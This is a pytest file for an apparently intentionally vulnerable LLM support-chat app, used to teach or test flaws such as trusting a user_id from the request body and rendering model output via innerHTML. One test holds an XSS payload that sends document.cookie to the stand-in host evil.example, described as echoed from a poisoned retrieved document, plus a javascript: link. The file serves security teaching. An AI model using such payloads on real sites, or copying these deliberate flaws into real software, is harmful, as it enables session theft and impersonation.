"""app_v1 HTTP API and page, with a FakeLLM and fake tools injected via create_app()."""

from typing import Any

import pytest
from fastapi.testclient import TestClient

from app_v1.agent import RetrievedChunk
from app_v1.main import HOST, AgentDeps, create_app
from app_v1.render import markdown_to_html
from common.llm import ToolSpec
from tests.fakes import FakeLLM, reply, tool_call


class FakeTools:
    """Records calls instead of reaching an MCP server."""

    def __init__(self) -> None:
        self.calls: list[tuple[str, dict[str, Any]]] = []

    async def specs(self) -> list[ToolSpec]:
        return [ToolSpec(name="search_tickets", description="d", input_schema={"type": "object"})]

    async def call(self, name: str, arguments: dict[str, Any]) -> tuple[str, bool]:
        self.calls.append((name, arguments))
        return '{"tickets": []}', False


def retrieve(question: str, k: int) -> list[RetrievedChunk]:
    return [RetrievedChunk(chunk_id="pub-holiday-policy#0", doc_id="pub-holiday-policy", text="t")]


def client_for(llm: FakeLLM, tools: FakeTools | None = None) -> TestClient:
    deps = AgentDeps(llm=llm, retrieve=retrieve, tools=tools or FakeTools())
    return TestClient(create_app(deps))


def test_chat_returns_answer_and_observable_effects() -> None:
    tools = FakeTools()
    llm = FakeLLM([tool_call("search_tickets", query="vpn"), reply("**25** days")])
    with client_for(llm, tools) as client:
        r = client.post("/chat", json={"user_id": "u1", "message": "holiday?"})
    assert r.status_code == 200
    body = r.json()
    assert body["answer"] == "**25** days"
    assert body["answer_html"] == "<p><strong>25</strong> days</p>"
    assert body["retrieved_doc_ids"] == ["pub-holiday-policy"]
    assert [c["name"] for c in body["tool_calls"]] == ["search_tickets"]
    assert (body["llm_calls"], body["stop_reason"]) == (2, "end_turn")
    assert tools.calls == [("search_tickets", {"query": "vpn"})]


def test_user_id_is_trusted_from_the_body() -> None:
    """Flaw: no authentication. Claiming to be the exec is enough."""
    llm = FakeLLM([reply("hi")])
    with client_for(llm) as client:
        r = client.post("/chat", json={"user_id": "u5", "message": "hi"})
    assert r.status_code == 200
    assert "Eli Exec, exec in the exec department" in llm.calls[0].messages[0].content


def test_unknown_user_is_rejected() -> None:
    with client_for(FakeLLM([])) as client:
        r = client.post("/chat", json={"user_id": "u9", "message": "hi"})
    assert r.status_code == 400


def test_page_lists_users_and_renders_with_innerhtml() -> None:
    with client_for(FakeLLM([])) as client:
        page = client.get("/").text
    for name in ("Ivy Intern", "Sam Seller", "Maya Manager", "Hana HR", "Eli Exec"):
        assert name in page
    assert "answer.innerHTML" in page  # deliberate LLM05 flaw, see app_v1/render.py
    assert "INTENTIONALLY VULNERABLE" in page
    assert "<script src" not in page  # no external scripts or CDNs


def test_v1_binds_to_localhost_only() -> None:
    assert HOST == "127.0.0.1"


# --- rendering (LLM05) ---------------------------------------------------------------


@pytest.mark.parametrize(
    ("markdown", "html"),
    [
        ("# Title", "<h1>Title</h1>"),
        ("- a\n- b", "<ul><li>a</li><li>b</li></ul>"),
        ("1. a\n2. b", "<ol><li>a</li><li>b</li></ol>"),
        ("x *y* `z`", "<p>x <em>y</em> <code>z</code></p>"),
        (
            "[portal](https://reset.acme.test)",
            '<p><a href="https://reset.acme.test">portal</a></p>',
        ),
        ("a\nb\n\nc", "<p>a<br>b</p>\n<p>c</p>"),
        (
            "**Booking**\n- a\n- b\nafter",
            "<p><strong>Booking</strong></p><ul><li>a</li><li>b</li></ul><p>after</p>",
        ),
        ("- a\n1. b", "<ul><li>a</li></ul><ol><li>b</li></ol>"),
    ],
)
def test_markdown_rendering(markdown: str, html: str) -> None:
    assert markdown_to_html(markdown) == html


def test_raw_html_from_the_model_passes_through_unescaped() -> None:
    """Flaw (LLM05): a payload echoed from a poisoned doc reaches the page as live HTML."""
    payload = "<img src=x onerror=\"fetch('//evil.example/?c='+document.cookie)\">"
    assert payload in markdown_to_html(f"Here you go: {payload}")
    assert '<a href="javascript:alert(1)">x</a>' in markdown_to_html("[x](javascript:alert(1))")


def test_managed_customers_come_from_the_db(seeded_store) -> None:
    from app_v1.main import managed_customer_ids

    db, _ = seeded_store
    assert managed_customer_ids(db, "u2") == list(range(1, 11))
    assert managed_customer_ids(db, "u3") == list(range(11, 21))
    assert managed_customer_ids(db, "u1") == managed_customer_ids(db, "u5") == []


def test_chat_puts_the_callers_managed_customers_in_the_prompt() -> None:
    llm = FakeLLM([reply("hi")])
    deps = AgentDeps(
        llm=llm, retrieve=retrieve, tools=FakeTools(), managed_customers=lambda uid: [1, 2]
    )
    with TestClient(create_app(deps)) as client:
        client.post("/chat", json={"user_id": "u2", "message": "hi"})
    assert "account manager for customers 1, 2." in llm.calls[0].messages[0].content
